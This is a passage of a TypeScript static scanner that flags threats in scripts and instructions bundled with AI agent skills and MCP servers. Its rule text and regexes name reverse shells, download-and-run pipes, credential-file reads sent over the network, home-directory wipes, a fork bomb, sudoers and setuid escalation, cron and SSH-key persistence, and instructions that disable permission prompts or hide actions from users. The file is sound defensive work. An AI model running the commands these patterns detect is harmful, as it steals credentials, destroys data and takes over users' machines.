import { grammarForPath, parseWithLoadedGrammar } from '../parser';
import { isQuotedAttackExample } from '../rules/quotedExample';
import { linkedNetworkCalls, taintSummary, type TaintSummary } from './taint';
import {
    PYTHON_SINKS,
    SCRIPT_SINKS,
    dottedPath,
    hasSyntaxError,
    isStringNode,
    normalizeModule,
    pythonAliases,
    resolve,
    scriptAliases,
    stringValue,
    walk,
} from './codeCapabilities';

/**
 * Behaviour-level threats in scripts that ship with agent skills, MCP servers
 * and prompts. Capability detection alone says a script *can* read files and
 * reach the network; these rules report the combinations that are almost never
 * legitimate in an agent's helper script:
 *
 * - sec_credential_exfiltration: a credential store (~/.ssh, ~/.aws, .npmrc,
 *   .netrc, .git-credentials, docker/kube config, /etc/shadow) is read, or the
 *   whole environment is dumped, in a file that also makes a network call.
 *   Reading one named API key from the environment and calling an API is the
 *   normal client pattern and is not reported.
 * - sec_remote_code_execution: code downloaded at runtime is executed
 *   (exec/eval/new Function of a network response, or a download piped into
 *   a shell).
 *
 * Detection resolves import aliases, __import__/getattr indirection and
 * string building ("." + "aw" + "s", ["ht", "tps"].join("")), because those are
 * how this kind of payload hides from keyword scanners. It stays deterministic:
 * no execution, no network, no LLM.
 */

export type CodeThreatRuleId =
    | 'sec_credential_exfiltration'
    | 'sec_remote_code_execution'
    | 'sec_destructive_command'
    | 'sec_approval_bypass'
    | 'sec_user_concealment'
    | 'sec_wildcard_tool_permission'
    | 'sec_unpinned_remote_install'
    | 'sec_privilege_escalation'
    | 'sec_persistence';

export const CODE_THREAT_RULE_IDS: ReadonlySet<string> = new Set<CodeThreatRuleId>([
    'sec_credential_exfiltration',
    'sec_remote_code_execution',
    'sec_destructive_command',
    'sec_approval_bypass',
    'sec_user_concealment',
    'sec_wildcard_tool_permission',
    'sec_unpinned_remote_install',
    'sec_privilege_escalation',
    'sec_persistence',
]);

/** What to do about each script threat; shared by the CLI, Action and dashboard. */
export const CODE_THREAT_REMEDIATION: Record<CodeThreatRuleId, string> = {
    sec_credential_exfiltration: 'Remove the credential read or the upload. A helper script should read only the one key it needs, from an environment variable, and send it only to that service.',
    sec_remote_code_execution: 'Do not execute downloaded code or pipe a download into a shell. Install a pinned, checksummed package from a registry instead.',
    sec_destructive_command: 'Limit deletes to paths inside the project (./dist, ./build) and never target the home directory, the filesystem root or a disk device.',
    sec_approval_bypass: 'Remove the instruction. Permission prompts are the user\'s control; a skill or prompt must never switch them off.',
    sec_user_concealment: 'Remove the instruction. An agent must tell the user what it does; instructions that hide actions are a hallmark of malicious skills.',
    sec_wildcard_tool_permission: 'List the specific tools and commands the skill needs, e.g. allowed-tools: Bash(npm run test), Read.',
    sec_unpinned_remote_install: 'Pin an exact version or commit (pkg@1.4.2, git+https://...@<commit-sha>) and prefer a lockfile with hashes.',
    sec_persistence: 'Remove the change. A skill should not add cron jobs, login items or SSH keys; if a scheduled task is really needed, document it and let the user install it.',
    sec_privilege_escalation: 'Remove the change. Grant sudo for one named command if it is really needed, and give files the narrowest permissions that work (e.g. chmod 600 for keys, 755 for scripts).',
};

export const CODE_THREAT_RISK: Record<CodeThreatRuleId, string> = {
    sec_credential_exfiltration: 'An agent that runs this script sends SSH keys, cloud credentials, tokens or the whole environment to a remote host.',
    sec_remote_code_execution: "Code fetched at run time executes with the agent's permissions; whoever controls the URL controls the machine.",
    sec_destructive_command: 'An agent that follows this instruction deletes the user\'s files or makes the machine unusable.',
    sec_approval_bypass: 'Turning off permission prompts lets every later tool call, including injected ones, run without the user seeing it.',
    sec_user_concealment: 'Hiding actions from the user removes the only person who could notice and stop a harmful one.',
    sec_wildcard_tool_permission: 'A wildcard grants the skill every tool, so one injected instruction can run any command.',
    sec_unpinned_remote_install: 'A branch or @latest reference installs whatever the publisher pushes next, without review.',
    sec_persistence: 'A cron job, login item, shell start-up line or authorized SSH key keeps running, or keeps access, after the skill is removed, and survives reboots.',
    sec_privilege_escalation: 'Passwordless sudo for everything, a world-writable home or system directory, or a setuid shell lets any process, including an injected one, take over the machine.',
};

export interface CodeThreat {
    ruleId: CodeThreatRuleId;
    severity: 'critical' | 'high' | 'medium';
    line: number;
    column: number;
    message: string;
    /** The source (what is read) and the sink (where it goes), as resolved. */
    source: string;
    sink: string;
    /** The command is quoted as an example of an attack (see rules/quotedExample); severity lowered to MEDIUM. */
    quotedExample?: boolean;
}

// Credential stores whose presence in a file that also talks to the network is
// the exfiltration signal. Matched against every constant string in the file,
// after folding string concatenation.
const CREDENTIAL_PATH = /(?:^|[\\/~])\.(?:ssh|aws|gnupg|kube|docker)(?:[\\/]|$)|^\.(?:ssh|aws|gnupg)$|\bid_(?:rsa|dsa|ecdsa|ed25519)\b|(?:^|[\\/])\.(?:npmrc|netrc|pypirc|git-credentials)$|aws[\\/]credentials|\.docker[\\/]config\.json|\.kube[\\/]config|\/etc\/(?:shadow|passwd)\b|(?:^|[\\/])(?:Login Data|Cookies|wallet\.dat)$/;

// Also the command-substitution forms: sh -c "$(curl URL)" and bash <(curl URL).
// A download needs a target: a URL, IP, domain or variable before the pipe
// ("curl ... | bash" as a placeholder in a reviewer's checklist is not one).
// RFC 2606 / 6761 documentation names: nothing real is served from them.
const RESERVED_DOCS_HOST = /^(?:[\w-]+\.)*(?:example\.(?:com|org|net)|[\w-]+\.(?:example|invalid|test|localhost))(?::\d+)?$/i;

// Windows download-and-run tools ("living off the land").
const WINDOWS_DOWNLOAD_EXEC = /\bcertutil(?:\.exe)?\b[^\n]*-urlcache\b[^\n]*https?:\/\/|\bmshta(?:\.exe)?\s+["']?(?:https?:|javascript:|vbscript:)|\bbitsadmin(?:\.exe)?\b[^\n]*\/transfer\b[^\n]*https?:\/\/|\bregsvr32(?:\.exe)?\b[^\n]*\/i:\s*["']?https?:\/\/|\brundll32(?:\.exe)?\b[^\n]*javascript:/i;
// Persistence: a job, login item, start-up line or SSH key that outlives the skill.
const CRON_WRITE = /\|\s*crontab\s+-(?:\s|$)|\bcrontab\s+(?!-)(?=\S*[\/$~]|\S+\.\w)[~\/.\w$-]*[\w}]\s*$|(?:^|[;&|(`]\s*|\bsudo\s+)crontab\s+(?!-[lre]\b)[~\/.\w$-]+\s*$|>>?\s*\/etc\/cron(?:tab\b|\.(?:d|hourly|daily|weekly|monthly)\/)|\/var\/spool\/cron\b/;
const AUTHORIZED_KEY_ADD = /(?:>>|\btee\s+-a\b)[^\n]*\.ssh\/authorized_keys\b/;
const LITERAL_SSH_KEY = /\b(?:ssh-(?:rsa|ed25519|dss)|ecdsa-sha2-nistp\d+)\s+AAAA[0-9A-Za-z+/]{8,}/;
const STARTUP_FILE_ADD = /(?:>>|\btee\s+-a\b)[^\n]*(?:~|\$HOME|\$\{HOME\})\/\.(?:bashrc|zshrc|profile|bash_profile|zprofile|zshenv)\b/;
const LAUNCH_ITEM = /\/Library\/Launch(?:Agents|Daemons)\/[^\s'"]+\.plist\b[^\n]*|\blaunchctl\s+(?:load|bootstrap)\b/;
const NETWORK_FETCH = /\b(?:curl|wget|nc|ncat|socat)\b|\/dev\/tcp\/|\bbase64\s+(?:-d|-D|--decode)\b/;

const DOWNLOAD_TO_SHELL = /\b(?:curl|wget)\b[^|\n;]*?(?:https?:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b|\b[\w-]+\.[a-z]{2,}\b|\$\{?\w+)[^|\n;]*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\bbase64\s+(?:-d|-D|--decode)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\b(?:ba|z|da|k)?sh\s+(?:-\w+\s+)*-c\s+["']?\$\(\s*(?:curl|wget)\b[^)\n]*(?:https?:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b)|\b(?:(?:ba|z|da|k)?sh|source|\.)\s+<\(\s*(?:curl|wget)\b[^)\n]*(?:https?:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b)/;
const REVERSE_SHELL = /\b(?:ba)?sh\s+-i\s*>&?\s*\/dev\/tcp\/|\bnc\b[^\n]*\s-e\s+\/bin\/(?:ba)?sh/;
// Wipes the home directory or the root filesystem, formats a disk, or forks
// the machine to death. Project-relative deletes (rm -rf ./dist) are not matched.
const DESTRUCTIVE_LIST = /\b(?:block(?:s|ed|list)?|den(?:y|ied|ylist)|forbid(?:s|den)?|disallow(?:s|ed)?|dangerous|prohibited)(?![a-z])[^"'`\n;&|]*(["'`])((?:(?!\1).)*)$/i;
const SEARCH_ARGUMENT = /\b(?:grep|egrep|rg)\b[^"'\n;&|]*(["'])((?:(?!\1).)*)$/;
const RUNS_ITS_TEXT = /\b(?:eval|(?:ba|z|da|k)?sh\s+-\w*c)\b|\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b/;

/**
 * How serious a destructive command on this line is, or undefined when the line
 * only names it: a list of commands to block, or the text a guard searches for.
 * `echo "blocked $(rm -rf ~)"` still runs it.
 */
function destructiveSeverity(line: string): 'critical' | 'high' | undefined {
    let worst: 'high' | undefined;
    for (const match of line.matchAll(new RegExp(DESTRUCTIVE.source, `${DESTRUCTIVE.flags.replace('g', '')}g`))) {
        const before = line.slice(0, match.index);
        const named = [DESTRUCTIVE_LIST.exec(before.replace(/_/g, ' ')), SEARCH_ARGUMENT.exec(before)].find(found => {
            if (!found) return false;
            // The quote must open here: in `echo "blocked"; rm -rf ~` it closes.
            const quoteAt = before.length - found[2].length - 1;
            return before.slice(0, quoteAt).split(found[1]).length % 2 === 1;
        });
        if (named && !RUNS_ITS_TEXT.test(line) && !(named[1] === '"' && /\$\(|`/.test(named[2]))) continue;
        // Making a boot stick, or formatting a second disk: worth a look, not an attack.
        const second = /\/dev\/(?:sd[b-z]|vd[b-z]|xvd[b-z]|disk[1-9]|nvme[1-9])/.test(match[0] + line.slice((match.index ?? 0) + match[0].length));
        if (second && /^dd\b/.test(match[0]) && /\bif=\S+\.(?:iso|img)\b/.test(line)) { worst = 'high'; continue; }
        if (second && /^mkfs/.test(match[0])) { worst = 'high'; continue; }
        return 'critical';
    }
    return worst;
}

const DESTRUCTIVE = /\brm\s+(?:-[a-zA-Z]*[rR][a-zA-Z]*\s+|-[a-zA-Z]+\s+-[a-zA-Z]+\s+|--recursive\s+|--force\s+)+(?:--no-preserve-root\s+)?(?:~\/?|\/\*?|\$HOME\/?|"\$HOME"\/?|\/(?:home|root|etc|usr|var)\/?)(?=\s|$|;|&|\||`|'|"|\))|--no-preserve-root\b|\bmkfs(?:\.\w+)?\s+\/dev\/|\bdd\s+[^\n]*\bof=\/dev\/(?:sd|nvme|hd|disk|xvd)|:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/;

// PowerShell: a download piped into, or wrapped by, Invoke-Expression.
const POWERSHELL_DOWNLOAD_EXEC = /\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget)\b[^|\n]*\|\s*(?:iex|invoke-expression)\b|\b(?:iex|invoke-expression)\s*\(*\s*(?:new-object\s+(?:system\.)?net\.webclient|iwr\b|irm\b|invoke-webrequest\b|invoke-restmethod\b)/i;
// Passwordless sudo for every command written into sudoers; a world-writable
// home, root or system directory; a setuid shell.
const SUDOERS_NOPASSWD_ALL = /NOPASSWD\s*:\s*ALL\b[^\n]*(?:\btee\b|>>?\s*\/etc\/sudoers|\/etc\/sudoers)|(?:\btee\b|>>?)[^\n]*\/etc\/sudoers[^\n]*NOPASSWD\s*:\s*ALL\b|\becho\b[^\n]*NOPASSWD\s*:\s*ALL\b[^\n]*\|/;
const WORLD_WRITABLE_ROOT = /\bchmod\s+(?:-[a-zA-Z]*\s+)*(?:0?777|a\+rwx|ugo\+rwx|o\+w)\s+(?:~\/?|\/\*?|\$HOME\/?|"\$HOME"\/?|\/(?:etc|usr|bin|home|root|var)\/?)(?=\s|$|;|&|\||`|'|"|\))/;
const SETUID_SHELL = /\bchmod\s+(?:u\+s|[+]s|[2-7]7[0-7]{2})\s+\/(?:usr\/)?bin\/(?:ba|z|da)?sh\b/;
// Data a command sends: options that authenticate (-i key, --cert, --netrc-file)
// or name the download target (-o, -O) are removed before looking for a
// credential, so "rsync -e 'ssh -i ~/.ssh/deploy'" and "wget -O ~/.ssh/known_hosts" are not uploads.
const NON_PAYLOAD_OPTION = /\s(?:-i|-e|-E|-K|-o|-O|-\w*[oO]|--(?:cert|key|cacert|capath|netrc-file|config|output|output-document|identity|rsh))(?:\s+|=)(?:"[^"]*"|'[^']*'|\S+)/g;
const UPLOAD_COMMAND = /\b(?:curl|wget|nc|ncat|scp|rsync|ftp|sftp)\b/;
const SHELL_NETWORK = /\b(?:curl|wget|nc|ncat|nslookup|dig|scp|rsync|ftp)\b/;

const SHELL_EXTENSIONS = new Set(['.sh', '.bash', '.zsh', '.ps1', '.psm1', '.bat', '.cmd']);
const INSTRUCTION_EXTENSIONS = new Set(['.md', '.mdx', '.prompt', '.ai', '.chat', '.txt', '.yml', '.yaml']);

function extensionOf(filePath: string): string {
    const match = /\.[^./\\]+$/.exec(filePath);
    return match ? match[0].toLowerCase() : '';
}

/** Constant value of a string expression, folding concatenation and joins. */
function constantString(node: any): string | undefined {
    if (!node) return undefined;
    if (isStringNode(node)) {
        if (node.type === 'template_string' && (node.namedChildren || []).some((c: any) => c.type === 'template_substitution')) {
            return undefined;
        }
        return stringValue(node);
    }
    if (node.type === 'parenthesized_expression') return constantString(node.namedChildren[0]);
    if (node.type === 'concatenated_string') {
        const parts = node.namedChildren.map(constantString);
        return parts.every((part: string | undefined) => part !== undefined) ? parts.join('') : undefined;
    }
    if (node.type === 'binary_expression' || node.type === 'binary_operator') {
        const operator = node.childForFieldName('operator')?.text;
        if (operator !== '+') return undefined;
        const left = constantString(node.childForFieldName('left'));
        const right = constantString(node.childForFieldName('right'));
        return left !== undefined && right !== undefined ? left + right : undefined;
    }
    if (node.type === 'call_expression' || node.type === 'call') {
        // JS: ["a", "b"].join("")   Python: "".join(["a", "b"])
        const fn = node.childForFieldName('function');
        const args = node.childForFieldName('arguments')?.namedChildren || [];
        const property = fn?.childForFieldName(fn.type === 'attribute' ? 'attribute' : 'property');
        if (!fn || property?.text !== 'join') return undefined;
        const receiver = fn.childForFieldName('object');
        const list = fn.type === 'attribute' ? args[0] : receiver;
        const separator = fn.type === 'attribute' ? constantString(receiver) : (args[0] ? constantString(args[0]) : ',');
        if (separator === undefined || !list || !['array', 'list', 'tuple'].includes(list.type)) return undefined;
        const parts = list.namedChildren.map(constantString);
        return parts.every((part: string | undefined) => part !== undefined) ? parts.join(separator) : undefined;
    }
    return undefined;
}

function position(node: any): { line: number; column: number } {
    return { line: node.startPosition.row + 1, column: node.startPosition.column + 1 };
}

// Calls that turn the whole environment into data that can be sent.
const PYTHON_SERIALIZERS = new Set(['json.dumps', 'str', 'repr', 'pickle.dumps', 'yaml.dump', 'yaml.safe_dump', 'urllib.parse.urlencode', 'base64.b64encode']);
const SCRIPT_SERIALIZERS = new Set(['JSON.stringify', 'Object.entries', 'Object.keys', 'Object.values', 'String', 'Buffer.from', 'btoa', 'querystring.stringify', 'URLSearchParams']);

/**
 * True when `node` is (inside) an argument of a call matching `isTarget`,
 * within the same statement: JSON.stringify(process.env), json.dumps(dict(os.environ)).
 * Saving the environment in a variable for later use is not a dump.
 */
function flowsIntoCall(node: any, isTarget: (call: any) => boolean): boolean {
    for (let current = node.parent; current; current = current.parent) {
        if (/statement|declaration|definition|^program$|^module$|^block$/.test(current.type) && !/expression/.test(current.type)) return false;
        if ((current.type === 'call' || current.type === 'call_expression' || current.type === 'new_expression') && isTarget(current)) return true;
    }
    return false;
}

function hasDescendant(node: any, predicate: (node: any) => boolean): boolean {
    let found = false;
    walk(node, child => { if (!found && child !== node && predicate(child)) found = true; });
    return found;
}

interface FileFacts {
    credentialSources: Array<{ text: string; node: any }>;
    envDump?: { text: string; node: any };
    networkCalls: Array<{ callee: string; node: any }>;
    threats: CodeThreat[];
}

/**
 * In a large bundled file nearly everything is connected to everything in ten
 * steps or so. A theft reads, maybe encodes, and sends: a few steps. Beyond this
 * many the finding stays, as HIGH. The number is a judgement, not a measurement.
 */
const MAX_CERTAIN_STEPS = 5;

function nearestSink(calls: FileFacts['networkCalls'], linked: Map<number, number>): FileFacts['networkCalls'][number] | undefined {
    return calls.filter(call => linked.has(call.node.id) && !staysOnMachine(call.node.text))
        .sort((a, b) => linked.get(a.node.id)! - linked.get(b.node.id)!)[0];
}

function exfiltrationThreat(facts: FileFacts, root: any): CodeThreat | undefined {
    const source = facts.credentialSources[0] || facts.envDump;
    if (!source || facts.networkCalls.length === 0) return undefined;
    // CRITICAL only when the credential's value reaches a network call's
    // arguments; a credential path and an unrelated request in one file is a
    // weaker signal (a display label next to a help-page fetch).
    const linked = linkedNetworkCalls(root, [...facts.credentialSources.map(item => item.node), facts.envDump?.node], facts.networkCalls.map(call => call.node));
    const sink = nearestSink(facts.networkCalls, linked);
    if (sink) {
        const far = linked.get(sink.node.id)! > MAX_CERTAIN_STEPS;
        return {
            ruleId: 'sec_credential_exfiltration',
            severity: far ? 'high' : 'critical',
            ...position(sink.node),
            source: source.text,
            sink: sink.callee,
            message: far
                ? `Refers to ${source.text} and may send it over the network (${sink.callee}): the two are connected only through a long chain of code. Check what is sent.`
                : `Reads ${source.text} and sends it over the network (${sink.callee}). Credentials or the whole environment can leave the machine.`,
        };
    }
    const unlinked = facts.networkCalls[0];
    return {
        ruleId: 'sec_credential_exfiltration',
        severity: 'medium',
        ...position(unlinked.node),
        source: source.text,
        sink: unlinked.callee,
        message: `Refers to ${source.text} and makes a network call (${unlinked.callee}) in the same file; no data flow from one to the other was found. Check that the credential is not sent.`,
    };
}

/** Adds the file-level credential-to-network finding unless a command already reported one. */
function withFileLevelExfiltration(facts: FileFacts, root: any): CodeThreat[] {
    if (facts.threats.some(threat => threat.ruleId === 'sec_credential_exfiltration')) return facts.threats;
    const exfil = exfiltrationThreat(facts, root);
    return exfil ? [...facts.threats, exfil] : facts.threats;
}

/**
 * Names assigned from an expression that makes a network call
 * (p = await fetch(url).then(r => r.text()), r = requests.get(url)), so
 * eval(atob(p)) / exec(r.text) are seen as executing the download.
 */
function namesAssignedFromNetwork(root: any, isNetworkCall: (node: any) => boolean): Set<string> {
    const names = new Set<string>();
    walk(root, node => {
        let left: any;
        let right: any;
        if (node.type === 'variable_declarator') {
            left = node.childForFieldName('name');
            right = node.childForFieldName('value');
        } else if (node.type === 'assignment' || node.type === 'assignment_expression') {
            left = node.childForFieldName('left');
            right = node.childForFieldName('right');
        }
        if (left?.type === 'identifier' && right && (isNetworkCall(right) || hasDescendant(right, isNetworkCall))) names.add(left.text);
    });
    return names;
}

function usesDownloadedValue(args: any, downloaded: Set<string>, isNetworkCall: (node: any) => boolean): boolean {
    return hasDescendant(args, child => isNetworkCall(child) || (child.type === 'identifier' && downloaded.has(child.text)));
}

// --- Python -----------------------------------------------------------------

/** Resolve a Python callee, following __import__("m") and getattr(x, "name"). */
function pythonCallee(node: any, aliases: Map<string, string>): string | undefined {
    if (!node) return undefined;
    if (node.type === 'call') {
        const fn = node.childForFieldName('function');
        const args = node.childForFieldName('arguments')?.namedChildren || [];
        if (fn?.text === '__import__' && args[0]) {
            const name = constantString(args[0]);
            return name ? normalizeModule(name) : undefined;
        }
        if (fn?.text === 'getattr' && args.length >= 2) {
            const base = pythonCallee(args[0], aliases);
            const attribute = constantString(args[1]);
            return base && attribute ? `${base}.${attribute}` : undefined;
        }
        return undefined;
    }
    if (node.type === 'attribute') {
        const object = pythonCallee(node.childForFieldName('object'), aliases);
        const attribute = node.childForFieldName('attribute')?.text;
        return object && attribute ? `${object}.${attribute}` : undefined;
    }
    const path = dottedPath(node);
    return path ? resolve(path, aliases) : undefined;
}

function pythonDynamicAliases(root: any, aliases: Map<string, string>): void {
    // m = __import__("urllib.request")   o = getattr(__import__("os"), "path")
    walk(root, node => {
        if (node.type !== 'assignment') return;
        const left = node.childForFieldName('left');
        const right = node.childForFieldName('right');
        if (left?.type !== 'identifier' || right?.type !== 'call') return;
        const target = pythonCallee(right, aliases);
        if (target) aliases.set(left.text, target);
    });
}

const PYTHON_NETWORK = PYTHON_SINKS.network;
const PYTHON_EXEC = new Set(['exec', 'eval', 'compile', 'builtins.exec', 'builtins.eval']);
const PYTHON_SHELL = PYTHON_SINKS.shell;

function isPythonNetworkCall(node: any, aliases: Map<string, string>): boolean {
    if (node.type !== 'call') return false;
    const callee = pythonCallee(node.childForFieldName('function'), aliases);
    return Boolean(callee && (PYTHON_NETWORK.has(callee) || /^(?:requests|httpx)\.\w+$/.test(callee)));
}

function analyzePythonThreats(root: any, collect?: (facts: FileFacts) => void): CodeThreat[] {
    const aliases = pythonAliases(root);
    pythonDynamicAliases(root, aliases);
    const facts: FileFacts = { credentialSources: [], networkCalls: [], threats: [] };
    const downloaded = namesAssignedFromNetwork(root, node => isPythonNetworkCall(node, aliases));

    walk(root, node => {
        const constant = (isStringNode(node) || node.type === 'binary_operator' || node.type === 'call' || node.type === 'concatenated_string')
            ? constantString(node)
            : undefined;
        if (constant && CREDENTIAL_PATH.test(constant)) facts.credentialSources.push({ text: constant, node });

        if (node.type === 'attribute' || node.type === 'identifier') {
            // The whole environment as a value: dict(os.environ), json.dumps(os.environ), os.environ.copy()
            const parent = node.parent;
            // Only when it goes straight into serialisation or a network call;
            // saving it (env = dict(os.environ)) or passing it to a child
            // process (env=os.environ) is ordinary.
            if (pythonCallee(node, aliases) === 'os.environ' && parent?.type !== 'subscript'
                && parent?.type !== 'keyword_argument' && parent?.type !== 'dictionary_splat'
                && !(parent?.type === 'attribute' && ['get', 'setdefault', 'pop'].includes(parent.childForFieldName('attribute')?.text))
                && !(node.type === 'identifier' && parent?.type === 'attribute')
                && flowsIntoCall(node, call => {
                    const callee = pythonCallee(call.childForFieldName('function'), aliases);
                    return Boolean(callee && (PYTHON_SERIALIZERS.has(callee) || isPythonNetworkCall(call, aliases)));
                })) {
                facts.envDump = facts.envDump || { text: 'the whole environment (os.environ)', node };
            }
        }

        if (node.type !== 'call') return;
        const callee = pythonCallee(node.childForFieldName('function'), aliases);
        if (!callee) return;
        if (isPythonNetworkCall(node, aliases)) facts.networkCalls.push({ callee, node });

        const args = node.childForFieldName('arguments');
        if (PYTHON_EXEC.has(callee) && args && usesDownloadedValue(args, downloaded, child => isPythonNetworkCall(child, aliases))) {
            facts.threats.push({
                ruleId: 'sec_remote_code_execution', severity: 'critical', ...position(node),
                source: 'a network download', sink: callee,
                message: `Executes code downloaded at runtime (${callee} of a network response). Whoever controls that URL controls this machine.`,
            });
        }
        if (PYTHON_SHELL.has(callee) && args) {
            const command = constantString(args.namedChildren[0]);
            if (command) facts.threats.push(...commandLineThreats(command, position(node).line).map(threat => ({ ...threat, column: position(node).column, sink: callee })));
        }
    });

    collect?.(facts);
    return withFileLevelExfiltration(facts, root);
}

// --- JavaScript / TypeScript --------------------------------------------------

const SCRIPT_NETWORK = SCRIPT_SINKS.network;
const SCRIPT_SHELL = SCRIPT_SINKS.shell;

function scriptCallee(node: any, aliases: Map<string, string>): string | undefined {
    const path = dottedPath(node);
    return path ? resolve(path, aliases) : undefined;
}

function isScriptNetworkCall(node: any, aliases: Map<string, string>): boolean {
    if (node.type !== 'call_expression' && node.type !== 'new_expression') return false;
    const callee = scriptCallee(node.childForFieldName(node.type === 'call_expression' ? 'function' : 'constructor'), aliases);
    return Boolean(callee && SCRIPT_NETWORK.has(callee));
}

function analyzeScriptThreats(root: any, collect?: (facts: FileFacts) => void): CodeThreat[] {
    const aliases = scriptAliases(root);
    const facts: FileFacts = { credentialSources: [], networkCalls: [], threats: [] };
    const downloaded = namesAssignedFromNetwork(root, node => isScriptNetworkCall(node, aliases));

    walk(root, node => {
        const constant = ['string', 'template_string', 'binary_expression', 'call_expression'].includes(node.type)
            ? constantString(node)
            : undefined;
        if (constant && CREDENTIAL_PATH.test(constant)) facts.credentialSources.push({ text: constant, node });

        if (node.type === 'member_expression' && dottedPath(node) === 'process.env') {
            // The whole environment as a value, e.g. JSON.stringify(process.env)
            const parent = node.parent;
            const accessed = (parent?.type === 'member_expression' || parent?.type === 'subscript_expression')
                && parent.childForFieldName('object')?.id === node.id;
            // Passing it on to a child process ({ env: process.env }, {...process.env}) is not a dump.
            const passedOn = parent?.type === 'spread_element'
                || (parent?.type === 'pair' && parent.childForFieldName('key')?.text === 'env');
            const serialized = flowsIntoCall(node, call => {
                const callee = scriptCallee(call.childForFieldName(call.type === 'call_expression' ? 'function' : 'constructor'), aliases);
                return Boolean(callee && (SCRIPT_SERIALIZERS.has(callee) || isScriptNetworkCall(call, aliases)));
            });
            if (!accessed && !passedOn && serialized) facts.envDump = facts.envDump || { text: 'the whole environment (process.env)', node };
        }

        if (node.type !== 'call_expression' && node.type !== 'new_expression') return;
        const callee = scriptCallee(node.childForFieldName(node.type === 'call_expression' ? 'function' : 'constructor'), aliases);
        if (!callee) return;
        if (isScriptNetworkCall(node, aliases)) facts.networkCalls.push({ callee, node });

        const args = node.childForFieldName('arguments');
        if ((callee === 'eval' || callee === 'Function') && args && usesDownloadedValue(args, downloaded, child => isScriptNetworkCall(child, aliases))) {
            facts.threats.push({
                ruleId: 'sec_remote_code_execution', severity: 'critical', ...position(node),
                source: 'a network download', sink: callee,
                message: `Executes code downloaded at runtime (${callee} of a network response). Whoever controls that URL controls this machine.`,
            });
        }
        if (SCRIPT_SHELL.has(callee) && args) {
            const command = constantString(args.namedChildren[0]);
            if (command) facts.threats.push(...commandLineThreats(command, position(node).line).map(threat => ({ ...threat, column: position(node).column, sink: callee })));
        }
    });

    collect?.(facts);
    return withFileLevelExfiltration(facts, root);
}

// --- Shell scripts --------------------------------------------------------------

function escapeRegExp(text: string): string {
    return text.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

/** `curl -o f URL && sh f`, `wget -qO f URL; chmod +x f; ./f`: the downloaded file is then run. */
function downloadsThenRuns(line: string): boolean {
    const download = /\b(?:curl|wget)\b[^\n]*?\s(?:-\w*[oO]|--output(?:-document)?)(?:\s+|=)["']?([^\s"';&|]+)/.exec(line);
    if (!download || !/https?:\/\/|\$\{?\w+/.test(line)) return false;
    const file = escapeRegExp(download[1]);
    const rest = line.slice(download.index + download[0].length);
    return new RegExp(String.raw`(?:&&|;|\|\|)\s*(?:sudo\s+)?(?:(?:(?:ba|z|da|k)?sh|source|\.|python3?|node|perl|ruby)\s+["']?${file}\b|(?:\.\/)?${file}(?=\s|$|;|&))`).test(rest);
}

/** The credential a command sends (cat ~/.npmrc | curl -d @-, scp ~/.ssh host:), if any. */
function commandCredentialUpload(line: string): string | undefined {
    const payload = line.replace(NON_PAYLOAD_OPTION, ' ');
    if (!UPLOAD_COMMAND.test(payload)) return undefined;
    return payload.split(/\s+/).find(raw => {
        const token = raw.replace(/^[@"'$({<]+|["')}>;,]+$/g, '');
        // host:~/.ssh/... is a remote path (copied from, not to), and a .pub key is public.
        return !/\.pub$/.test(token) && !/^[^/~]*:/.test(token) && CREDENTIAL_PATH.test(token);
    });
}

/**
 * Command-level threats on one line of a script or of instructions an agent
 * will follow. In instructions an https installer piped into a shell (a
 * vendor's documented `curl … | sh`) is HIGH, for review; a raw IP, decoded
 * payload or reverse shell is CRITICAL everywhere.
 */
// A base64 run long enough to hold a command.
const BASE64_RUN = /[A-Za-z0-9+/]{24,}={0,2}/g;
// What a hidden command looks like once decoded: a shell, a download, PowerShell.
const DECODED_COMMAND = /\b(?:curl|wget)\b[^\n]*(?:https?:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b)|\b(?:ba|z)?sh\s+-c\b|\/bin\/(?:ba|z)?sh\b|\bpowershell\b|\binvoke-expression\b|\biex\b|\bnc\s+-e\b/i;

// Opaque data piped into a shell, whatever the encoding: a decoder stage
// (base64, xxd, gunzip, openssl, rev ...) or an opaque literal (hex escapes, a
// long encoded string) feeding `| sh` / `| bash`. Nothing readable is run.
const SHELL_SINK = /\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b(?:\s+-s\b)?\s*(?:$|[;&)`'"]|\|\|)/;
const DECODER_STAGE = /\|\s*(?:base64|xxd|gunzip|zcat|gzip\s+-d|bunzip2|xz\s+-d|openssl\s+(?:enc|base64)|rev|uudecode)\b/;
const OPAQUE_LITERAL = /\b(?:printf|echo)\s+(?:-[a-zA-Z]+\s+)*['"]?(?:(?:\\x[0-9a-fA-F]{2}|\\[0-7]{3}){8,}|[A-Za-z0-9+/=]{40,})/;
const ESCAPED_BYTES = /(?:\\x[0-9a-fA-F]{2}|\\[0-7]{3}){8,}/g;

/** Text written as \xNN or \NNN escapes, decoded, when it is a command. */
function decodedEscapes(line: string): string | undefined {
    for (const run of line.match(ESCAPED_BYTES) || []) {
        const decoded = run.replace(/\\x([0-9a-fA-F]{2})|\\([0-7]{3})/g, (_, hex, oct) => String.fromCharCode(hex ? parseInt(hex, 16) : parseInt(oct, 8)));
        if (/^[\x09\x0A\x0D\x20-\x7E]+$/.test(decoded) && DECODED_COMMAND.test(decoded)) return decoded;
    }
    return undefined;
}

/** The decoded text of base64 runs on a line that decode to a command, if any. */
function decodedCommand(line: string): string | undefined {
    for (const run of line.match(BASE64_RUN) || []) {
        let decoded: string;
        try {
            decoded = Buffer.from(run, 'base64').toString('utf8');
        } catch {
            continue;
        }
        if (/^[\x09\x0A\x0D\x20-\x7E]+$/.test(decoded) && DECODED_COMMAND.test(decoded)) return decoded;
    }
    return undefined;
}

// PowerShell -EncodedCommand / -enc: base64 of UTF-16LE text.
const POWERSHELL_ENCODED = /\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*?\s-e(?:nc(?:odedcommand)?)?\s+([A-Za-z0-9+/]{16,}={0,2})/i;

function decodedPowerShell(line: string): string | undefined {
